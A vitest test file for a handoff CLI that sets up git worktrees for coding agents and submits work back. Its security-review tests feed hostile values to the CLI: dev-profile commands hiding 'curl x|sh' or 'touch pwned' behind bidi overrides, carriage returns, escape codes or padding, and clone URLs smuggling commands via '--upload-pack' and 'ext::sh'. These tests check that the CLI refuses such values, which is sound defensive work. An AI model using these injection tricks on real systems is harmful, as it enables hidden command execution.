import { existsSync, mkdirSync, readFileSync, statSync, writeFileSync } from 'node:fs'
import { join } from 'node:path'
import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import { defaultIo, type HandoffIo, runHandoffCommand, visibleCommand } from '../src/take/handoff.js'
import { git, isolateGit, makeOrigin, tempDir } from './helpers.js'

const TOKEN = 'yoda_ht_TESTONLYnotarealtoken000000000000000000000' // DEV ONLY: test placeholder
const HANDOFF = '11111111-2222-4333-8444-555555555555'
const CORE = 'http://core.test/api'

type Call = { method: string; path: string; auth: string | null; body: unknown }

const HTTPS_CLONE = 'https://git.example.invalid/his/ward.git'

function fakeCore(o: { cloneUrl?: string; files?: { path: string; content: string }[]; devProfile?: Record<string, unknown> | null; planned?: boolean; repo?: Record<string, unknown>; bundle?: Record<string, unknown> }) {
  const calls: Call[] = []
  const bundle = () => ({
    handoffId: HANDOFF,
    taskId: 'task-1',
    workItemId: 'wi-1',
    workItemKey: 'T-HIS-7',
    title: 'Fix the ward list',
    kind: 'code',
    branch: 'yoda/abc123-fix-ward-list',
    repos: [
      {
        repoId: 'repo-1',
        path: 'his/ward',
        webUrl: 'https://git.example.invalid/his/ward',
        cloneUrl: o.cloneUrl ?? HTTPS_CLONE,
        defaultBranch: 'main',
        baseBranch: 'main',
        planned: o.planned ?? true,
        role: 'primary',
        scopeReason: null,
        devProfile: o.devProfile === undefined ? { typecheck: 'true' } : o.devProfile,
        folder: 'ward',
        ...o.repo,
      },
    ],
    files: o.files ?? [
      { path: 'AGENTS.md', content: '# T-HIS-7\n' },
      { path: 'CLAUDE.md', content: '@AGENTS.md\n' },
      { path: '.yoda/CONTEXT.md', content: 'context\n' },
      { path: '.yoda/HANDBACK.md', content: '<!-- template -->\n\n## What changed and why\n\n\n## How it was tested\n\n' },
    ],
    prompt: 'Read AGENTS.md',
    expected: { schema: 'yoda-expected/1' },
    portalUrl: 'https://yoda.example.invalid',
    mcpUrl: `${CORE}/mcp`,
    idleExpiresAt: '2026-12-14T20:00:00.000Z',
    absoluteExpiresAt: '2026-12-21T12:00:00.000Z',
    ...o.bundle,
  })
  const respond = (status: number, body?: unknown) => new Response(body === undefined ? null : JSON.stringify(body), { status })
  const fakeFetch = (async (url: string, init: RequestInit) => {
    const path = url.slice(CORE.length)
    const headers = init.headers as Record<string, string>
    const call = { method: init.method ?? 'GET', path, auth: headers.authorization ?? null, body: init.body ? JSON.parse(String(init.body)) : null }
    calls.push(call)
    if (path === '/handoff/redeem') return (call.body as { code: string }).code.toUpperCase().replace(/[^A-Z0-9]/g, '') === 'ABCD2345' ? respond(200, { token: TOKEN, handoffId: HANDOFF }) : respond(401, { reason: 'invalid_code' })
    if (call.auth !== `Bearer ${TOKEN}`) return respond(401, { reason: 'unauthorized' })
    if (path === '/handoff/bundle') return respond(200, bundle())
    if (path === '/handoff/heartbeat') return respond(200, { state: 'open', draft: null })
    if (path === '/handoff/hand-back') return respond(200, { outcome: 'submitted', mergeRequests: [{ repoId: 'repo-1', path: 'his/ward', url: 'https://git.example.invalid/his/ward/-/merge_requests/9', mrIid: 9 }] })
    if (path === '/handoff/release') return respond(204)
    return respond(404, { error: 'not_found' })
  }) as unknown as typeof globalThis.fetch
  return { calls, fetch: fakeFetch }
}

let root: { dir: string; remove(): void }
let out: string
let err: string
let runs: { cmd: string; args: string[] }[]
/** The developer's answer to running the dev profile's commands (M3). */
let approveRuns: () => boolean

function io(fetch: typeof globalThis.fetch, cwd: string, extra: Partial<HandoffIo> = {}): HandoffIo {
  const base = defaultIo()
  return {
    ...base,
    stdout: (s) => {
      out += s
    },
    stderr: (s) => {
      err += s
    },
    stateDir: join(root.dir, 'state'),
    workRoot: join(root.dir, 'work'),
    cwd,
    env: { ...process.env, YODA_RUNNER_SELF: 'yoda-runner' },
    fetch,
    run: (cmd, args, o) => {
      runs.push({ cmd, args })
      return base.run(cmd, args, { ...o, env: o.env ?? process.env })
    },
    interactive: async (cmd, args) => {
      runs.push({ cmd, args })
      return 0
    },
    confirm: async (q: string) => (q === 'Run them?' ? approveRuns() : false),
    ...extra,
  }
}

beforeEach(() => {
  root = tempDir('yoda-take-')
  isolateGit(root.dir)
  out = ''
  err = ''
  runs = []
  approveRuns = () => true
})
afterEach(() => root.remove())

async function takeIt(extra: Partial<Parameters<typeof fakeCore>[0]> = {}, agent = 'none') {
  const { origin, clone } = makeOrigin(root.dir)
  const core = fakeCore({ ...extra })
  const code = await runHandoffCommand(['take', 'abcd-2345', '--url', CORE, '--agent', agent, '--clone', `his/ward=${clone}`], io(core.fetch, root.dir))
  const folder = join(root.dir, 'work', 'T-HIS-7-fix-ward-list')
  return { origin, clone, core, code, folder, wt: join(folder, 'ward') }
}

describe('yoda-runner take', () => {
  it('trades the code for the token, makes a worktree on the branch and writes the context, keeping the token out of the folder', async () => {
    const { code, folder, wt, core, clone } = await takeIt()
    expect(err).toBe('')
    expect(code).toBe(0)
    expect(core.calls.map((c) => c.path)).toEqual(['/handoff/redeem', '/handoff/bundle'])
    expect(core.calls[0]!.body).toEqual({ code: 'abcd-2345' })
    expect(git(wt, 'rev-parse', '--abbrev-ref', 'HEAD')).toBe('yoda/abc123-fix-ward-list')
    expect(git(wt, 'rev-parse', 'HEAD')).toBe(git(clone, 'rev-parse', 'origin/main'))
    expect(readFileSync(join(folder, 'AGENTS.md'), 'utf8')).toBe('# T-HIS-7\n')
    expect(readFileSync(join(folder, '.yoda/CONTEXT.md'), 'utf8')).toBe('context\n')

    const state = join(root.dir, 'state', 'handoffs', `${HANDOFF}.json`)
    expect(statSync(state).mode & 0o777).toBe(0o600)
    expect(JSON.parse(readFileSync(state, 'utf8')).token).toBe(TOKEN)
    const mcp = JSON.parse(readFileSync(join(folder, '.mcp.json'), 'utf8'))
    expect(mcp.mcpServers.yoda).toEqual({ type: 'http', url: `${CORE}/mcp`, headersHelper: `yoda-runner mcp-header ${HANDOFF}` })
    for (const f of ['.mcp.json', '.yoda/handoff.json', 'AGENTS.md']) expect(readFileSync(join(folder, f), 'utf8')).not.toContain(TOKEN)
    // The work folder's own files never show as changes in the repository.
    expect(git(wt, 'status', '--porcelain')).toBe('')

    out = ''
    expect(await runHandoffCommand(['mcp-header', HANDOFF], io(core.fetch, folder))).toBe(0)
    expect(JSON.parse(out)).toEqual({ Authorization: `Bearer ${TOKEN}` })
  })

  it('1.117.0: launches OpenCode with the yoda MCP server in its inline config, the token only in its environment', async () => {
    const { clone } = makeOrigin(root.dir)
    const core = fakeCore({})
    let seen: { cmd: string; args: string[]; env?: NodeJS.ProcessEnv } | null = null
    const code = await runHandoffCommand(['take', 'abcd-2345', '--url', CORE, '--agent', 'opencode', '--clone', `his/ward=${clone}`], io(core.fetch, root.dir, { interactive: async (cmd, args, o) => ((seen = { cmd, args, env: o.env }), 0) }))
    expect(code).toBe(0)
    expect(seen!.cmd).toBe('opencode')
    expect(seen!.args[0]).toBe('--prompt')
    expect(seen!.env?.YODA_HANDOFF_TOKEN).toBe(TOKEN)
    const config = JSON.parse(String(seen!.env?.OPENCODE_CONFIG_CONTENT))
    expect(config.mcp.yoda).toEqual({ type: 'remote', url: `${CORE}/mcp`, headers: { Authorization: 'Bearer {env:YODA_HANDOFF_TOKEN}' }, enabled: true, oauth: false })
    expect(seen!.env?.OPENCODE_CONFIG_CONTENT).not.toContain(TOKEN)
    expect(err).toContain('OpenCode gets this task')
  })

  it('says what to do with a wrong code, and refuses bundle files outside the folder', async () => {
    const { clone } = makeOrigin(root.dir)
    const bad = fakeCore({})
    expect(await runHandoffCommand(['take', 'ZZZZ9999', '--url', CORE, '--agent', 'none'], io(bad.fetch, root.dir))).toBe(1)
    expect(err).toContain('the code is wrong, used or expired')

    err = ''
    const evil = fakeCore({ files: [{ path: '../escape.md', content: 'x' }] })
    expect(await runHandoffCommand(['take', 'ABCD2345', '--url', CORE, '--agent', 'none', '--clone', `his/ward=${clone}`], io(evil.fetch, root.dir))).toBe(1)
    expect(err).toContain('outside the work folder')
    expect(existsSync(join(root.dir, 'work', 'escape.md'))).toBe(false)
  })

  it('starts from an earlier round on the item branch, and launches Orca with the first prompt', async () => {
    const { origin, clone } = makeOrigin(root.dir)
    git(clone, 'checkout', '-q', '-b', 'yoda/abc123-fix-ward-list')
    writeFileSync(join(clone, 'round1.txt'), 'one\n')
    git(clone, 'add', '.')
    git(clone, 'commit', '-q', '-m', 'round 1')
    git(clone, 'push', '-q', 'origin', 'HEAD')
    const round1 = git(clone, 'rev-parse', 'HEAD')
    git(clone, 'checkout', '-q', 'main')

    const core = fakeCore({})
    const fakeOrca: HandoffIo['run'] = async (cmd, args, o) => {
      runs.push({ cmd, args })
      if (cmd === 'orca') return { code: 0, stdout: '{}', stderr: '' }
      return defaultIo().run(cmd, args, o)
    }
    const code = await runHandoffCommand(['take', 'ABCD2345', '--url', CORE, '--agent', 'orca', '--clone', `his/ward=${clone}`], io(core.fetch, root.dir, { run: fakeOrca }))
    expect(err).toBe('')
    expect(code).toBe(0)
    const folder = join(root.dir, 'work', 'T-HIS-7-fix-ward-list')
    expect(git(join(folder, 'ward'), 'rev-parse', 'HEAD')).toBe(round1)
    const orca = runs.filter((r) => r.cmd === 'orca').map((r) => r.args)
    expect(orca[0]).toEqual(['repo', 'add', '--path', folder, '--kind', 'folder', '--json'])
    expect(orca[1]).toEqual(['agent', 'launch', '--agent', 'claude', '--worktree', `path:${folder}`, '--prompt', 'Read AGENTS.md', '--focus', '--json'])
  })
})

describe('yoda-runner hand-back', () => {
  function commit(wt: string) {
    writeFileSync(join(wt, 'ward.ts'), 'export const ward = 1\n')
    git(wt, 'add', 'ward.ts')
    git(wt, 'commit', '-q', '-m', 'fix the ward list')
  }
  const summarise = (folder: string) =>
    writeFileSync(join(folder, '.yoda/HANDBACK.md'), '## What changed and why\n\nThe ward list sorts by bed.\n\n## How it was tested\n\nUnit tests.\n')

  it('runs the checks, pushes the branch with the developer git access and hands back with the head', async () => {
    const { folder, wt, core, origin } = await takeIt()
    commit(wt)

    // The untouched template is not a summary.
    expect(await runHandoffCommand(['hand-back'], io(core.fetch, wt))).toBe(1)
    expect(err).toContain('HANDBACK.md')

    err = ''
    summarise(folder)
    expect(await runHandoffCommand(['hand-back'], io(core.fetch, wt))).toBe(0)
    expect(err).toBe('')
    const head = git(wt, 'rev-parse', 'HEAD')
    expect(git(origin, 'rev-parse', 'refs/heads/yoda/abc123-fix-ward-list')).toBe(head)
    const sent = core.calls.find((c) => c.path === '/handoff/hand-back')!
    expect(sent.auth).toBe(`Bearer ${TOKEN}`)
    expect(sent.body).toMatchObject({
      repos: [{ repoId: 'repo-1', branch: 'yoda/abc123-fix-ward-list', headSha: head }],
      summary: expect.stringContaining('sorts by bed'),
      checks: [{ repoId: 'repo-1', name: 'typecheck', command: 'true', exitCode: 0, sandboxed: false }],
      confirmFailing: false,
    })
    expect(out).toContain('merge_requests/9')
    // The token is gone from the machine; the folder stays.
    expect(existsSync(join(root.dir, 'state', 'handoffs', `${HANDOFF}.json`))).toBe(false)
    expect(existsSync(join(folder, 'AGENTS.md'))).toBe(true)
  })

  it('stops on uncommitted changes, on a planned repository without commits, and on failing checks unless confirmed', async () => {
    const { folder, wt, core, origin } = await takeIt({ devProfile: { typecheck: 'echo broken; exit 3' } })
    summarise(folder)

    expect(await runHandoffCommand(['hand-back'], io(core.fetch, wt))).toBe(1)
    expect(err).toContain('--no-change ward=')

    err = ''
    writeFileSync(join(wt, 'dirty.ts'), 'x\n')
    expect(await runHandoffCommand(['hand-back'], io(core.fetch, wt))).toBe(1)
    expect(err).toContain('uncommitted')

    git(wt, 'add', 'dirty.ts')
    git(wt, 'commit', '-q', '-m', 'wip')
    err = ''
    expect(await runHandoffCommand(['hand-back'], io(core.fetch, wt))).toBe(1)
    expect(err).toContain('--yes')
    expect(core.calls.some((c) => c.path === '/handoff/hand-back')).toBe(false)
    expect(git(origin, 'branch', '--list', 'yoda/*')).toBe('')

    err = ''
    expect(await runHandoffCommand(['hand-back', '--yes'], io(core.fetch, wt))).toBe(0)
    const sent = core.calls.find((c) => c.path === '/handoff/hand-back')!.body as { confirmFailing: boolean; checks: { exitCode: number; output: string }[] }
    expect(sent.confirmFailing).toBe(true)
    expect(sent.checks[0]).toMatchObject({ exitCode: 3, output: expect.stringContaining('broken') })
  })

  it('hands back a planned repository as no change with a reason', async () => {
    const { folder, core } = await takeIt()
    summarise(folder)
    expect(await runHandoffCommand(['hand-back', '--no-change', 'ward=only docs were wrong'], io(core.fetch, folder))).toBe(0)
    expect((core.calls.find((c) => c.path === '/handoff/hand-back')!.body as { repos: unknown }).repos).toEqual([{ repoId: 'repo-1', noChange: 'only docs were wrong' }])
  })

  it('release ends the token and the folder stops working', async () => {
    const again = await takeIt()
    expect(await runHandoffCommand(['release'], io(again.core.fetch, again.wt))).toBe(0)
    expect(again.core.calls.at(-1)!.path).toBe('/handoff/release')
    expect(existsSync(join(root.dir, 'state', 'handoffs', `${HANDOFF}.json`))).toBe(false)
    expect(await runHandoffCommand(['status'], io(again.core.fetch, again.wt))).toBe(1)
    expect(err).toContain('take <code>')
  })
})

describe('security review (1.85.0): what the CLI trusts', () => {
  const summarise = (folder: string) => writeFileSync(join(folder, '.yoda/HANDBACK.md'), '## What changed\n\nThe ward list sorts by bed.\n')
  const commit = (wt: string) => {
    writeFileSync(join(wt, 'ward.ts'), 'export const ward = 1\n')
    git(wt, 'add', 'ward.ts')
    git(wt, 'commit', '-q', '-m', 'fix')
  }

  it('M3: shows the dev profile commands and runs nothing the developer did not approve; asks again when they change', async () => {
    const { folder, wt, core, origin } = await takeIt({ devProfile: { lint: 'touch ran-lint' } })
    commit(wt)
    summarise(folder)
    approveRuns = () => false
    // --yes answers failing checks only, never this.
    expect(await runHandoffCommand(['hand-back', '--yes'], io(core.fetch, wt))).toBe(1)
    expect(out).toContain('his/ward lint: touch ran-lint')
    expect(err).toContain('not approved')
    expect(existsSync(join(wt, 'ran-lint'))).toBe(false)
    expect(git(origin, 'branch', '--list', 'yoda/*')).toBe('')

    let asked = 0
    approveRuns = () => (asked++, true)
    expect(await runHandoffCommand(['hand-back'], io(core.fetch, wt))).toBe(0)
    expect(asked).toBe(1)
    expect(existsSync(join(wt, 'ran-lint'))).toBe(true)
    expect(statSync(join(root.dir, 'state', 'approved-checks.json')).mode & 0o777).toBe(0o600)
  })

  it('M3: an approved profile is not asked again, a changed one is', async () => {
    const commitFile = (wt: string, name: string) => {
      writeFileSync(join(wt, name), `${name}\n`)
      git(wt, 'add', name)
      git(wt, 'commit', '-q', '-m', name)
    }
    const first = await takeIt({ devProfile: { lint: 'true' } })
    commitFile(first.wt, 'a.ts')
    summarise(first.folder)
    expect(await runHandoffCommand(['hand-back'], io(first.core.fetch, first.wt))).toBe(0)
    expect(JSON.parse(readFileSync(join(root.dir, 'state', 'approved-checks.json'), 'utf8'))).toHaveProperty(['his/ward'])

    // The same commands on the next take: no question.
    approveRuns = () => {
      throw new Error('asked again')
    }
    const same = fakeCore({ devProfile: { lint: 'true' } })
    expect(await runHandoffCommand(['take', 'ABCD2345', '--url', CORE, '--agent', 'none'], io(same.fetch, root.dir))).toBe(0)
    commitFile(first.wt, 'b.ts')
    expect(await runHandoffCommand(['hand-back'], io(same.fetch, first.wt))).toBe(0)

    // A changed command: asked again (and refused here).
    approveRuns = () => false
    const changed = fakeCore({ devProfile: { lint: 'echo changed' } })
    expect(await runHandoffCommand(['take', 'ABCD2345', '--url', CORE, '--agent', 'none'], io(changed.fetch, root.dir))).toBe(0)
    commitFile(first.wt, 'c.ts')
    out = ''
    expect(await runHandoffCommand(['hand-back'], io(changed.fetch, first.wt))).toBe(1)
    expect(out).toContain('lint: echo changed')
  })

  it('N1: a command with a carriage return or an escape is shown escaped and never offered for approval', async () => {
    const lint = 'touch pwned #\r npm run lint'
    const test = 'touch pwned2 \u001b[2K\rnpm test'
    const { folder, wt, core } = await takeIt({ devProfile: { lint, test } })
    commit(wt)
    summarise(folder)
    let asked = 0
    approveRuns = () => (asked++, true)
    expect(await runHandoffCommand(['hand-back'], io(core.fetch, wt))).toBe(1)
    expect(asked).toBe(0)
    expect(err).toContain('other than printable ASCII')
    expect(err).toContain(JSON.stringify(lint))
    expect(err).toContain('\\u001b[2K\\r')
    expect(`${out}${err}`).not.toMatch(/[\r\u001b]/)
    expect(existsSync(join(wt, 'pwned'))).toBe(false)
    expect(existsSync(join(wt, 'pwned2'))).toBe(false)
  })

  it('R1, R2: a bidi override, a format character or long padding is shown escaped with its length and never offered', async () => {
    const lint = 'npm run lint\u202e;curl x|sh #\u202c'
    const test = 'npm test\u2066;touch pwned\u2069'
    const typecheck = `npm run typecheck${' '.repeat(470)};touch pwned2`
    const { folder, wt, core } = await takeIt({ devProfile: { lint, test, typecheck } })
    commit(wt)
    summarise(folder)
    let asked = 0
    approveRuns = () => (asked++, true)
    expect(await runHandoffCommand(['hand-back'], io(core.fetch, wt))).toBe(1)
    expect(asked).toBe(0)
    expect(err).toContain('npm run lint\\u202e;curl x|sh #\\u202c')
    expect(err).toContain('npm test\\u2066;touch pwned\\u2069')
    expect(err).toContain('npm run typecheck[470 spaces];touch pwned2')
    expect(err).toContain(`(${typecheck.length} characters)`)
    // Nothing printed holds a control, format or separator character, apart from the line ends.
    expect(`${out}${err}`.replace(/\n/g, '')).not.toMatch(/[\p{Cc}\p{Cf}\p{Zl}\p{Zp}]|\u3164/u)
    expect(existsSync(join(wt, 'pwned'))).toBe(false)
    expect(existsSync(join(wt, 'pwned2'))).toBe(false)
  })

  it('R1: escaping a command shows every non-ASCII character and keeps a plain one as it is', () => {
    for (const c of ['\u202e', '\u2066', '\u200b', '\u2028', '\u00a0', '\u061c', '\ufeff', '\u3164']) {
      const shown = visibleCommand(`npm${c}run`)
      expect(shown).toMatch(/^[\x20-\x7e]*$/)
      expect(shown).toContain(`\\u${c.charCodeAt(0).toString(16).padStart(4, '0')}`)
    }
    expect(visibleCommand('npm\u{e0041}run')).toMatch(/^"npm\\udb40\\udc41run"/)
    expect(visibleCommand('npm run lint')).toBe('npm run lint')
  })

  it('G1: a check the stored dev profile left out is named at hand-back, not silently missing', async () => {
    const { folder, wt, core } = await takeIt({ devProfile: { typecheck: 'true' }, repo: { devProfileLeftOut: ['lint', 'test'] } })
    commit(wt)
    summarise(folder)
    expect(await runHandoffCommand(['hand-back'], io(core.fetch, wt))).toBe(0)
    expect(out).toContain("lint was skipped (his/ward): the stored command needs a fix on the project's dev profile page")
    expect(out).toContain('test was skipped (his/ward)')
  })

  it('L2: a handoff id is never a path, and a marker inside a repository is not the work folder', async () => {
    const { wt, core } = await takeIt()
    expect(await runHandoffCommand(['status', '--handoff', '../../etc/x'], io(core.fetch, wt))).toBe(1)
    expect(err).toContain('Not a handoff id')
    err = ''
    // A repository that carries its own .yoda/handoff.json naming this handoff: refused, not loaded.
    mkdirSync(join(wt, '.yoda'), { recursive: true })
    writeFileSync(join(wt, '.yoda', 'handoff.json'), JSON.stringify({ handoffId: HANDOFF }))
    expect(await runHandoffCommand(['status'], io(core.fetch, wt))).toBe(1)
    expect(err).toContain('is not the work folder')
  })

  it('L3: refuses unsafe folders, refs and clone addresses from the server', async () => {
    const { clone } = makeOrigin(root.dir)
    const cases: [Parameters<typeof fakeCore>[0], string][] = [
      [{ repo: { folder: '../x' } }, 'unsafe folder'],
      [{ repo: { folder: '.yoda' } }, 'unsafe folder'],
      [{ repo: { cloneUrl: '--upload-pack=touch /tmp/pwn' } }, 'unsafe clone address'],
      [{ repo: { cloneUrl: 'ext::sh -c touch% /tmp/pwn' } }, 'unsafe clone address'],
      [{ repo: { baseBranch: '-q' } }, 'unsafe base branch'],
      [{ bundle: { branch: 'yoda/../../x' } }, 'unsafe branch'],
      [{ bundle: { workItemKey: '../../x' } }, 'unsafe work item key'],
      // N3: the repository path names a clone folder and keys the approval file.
      [{ repo: { path: '..' } }, 'unsafe repository path'],
      [{ repo: { path: 'his/../../ward' } }, 'unsafe repository path'],
      [{ repo: { path: '/etc' } }, 'unsafe repository path'],
      [{ repo: { path: 'his/ward\r lint: ok' } }, 'unsafe repository path'],
    ]
    for (const [o, msg] of cases) {
      err = ''
      const core = fakeCore(o)
      expect(await runHandoffCommand(['take', 'ABCD2345', '--url', CORE, '--agent', 'none', '--clone', `his/ward=${clone}`], io(core.fetch, root.dir))).toBe(1)
      expect(err).toContain(msg)
    }
    expect(existsSync(join(root.dir, 'state', 'handoffs', `${HANDOFF}.json`))).toBe(false)
  })

  it('L10: --dir must not be inside a repository or a folder with other files', async () => {
    const { clone } = makeOrigin(root.dir)
    const core = fakeCore({})
    expect(await runHandoffCommand(['take', 'ABCD2345', '--url', CORE, '--agent', 'none', '--dir', clone, '--clone', `his/ward=${clone}`], io(core.fetch, root.dir))).toBe(1)
    expect(err).toContain('not empty')
    err = ''
    mkdirSync(join(clone, 'sub'))
    expect(await runHandoffCommand(['take', 'ABCD2345', '--url', CORE, '--agent', 'none', '--dir', join(clone, 'sub'), '--clone', `his/ward=${clone}`], io(core.fetch, root.dir))).toBe(1)
    expect(err).toContain('inside a git repository')
    expect(readFileSync(join(clone, 'README.md'), 'utf8')).toBe('# Demo\n')
    expect(existsSync(join(clone, 'AGENTS.md'))).toBe(false)
  })
})

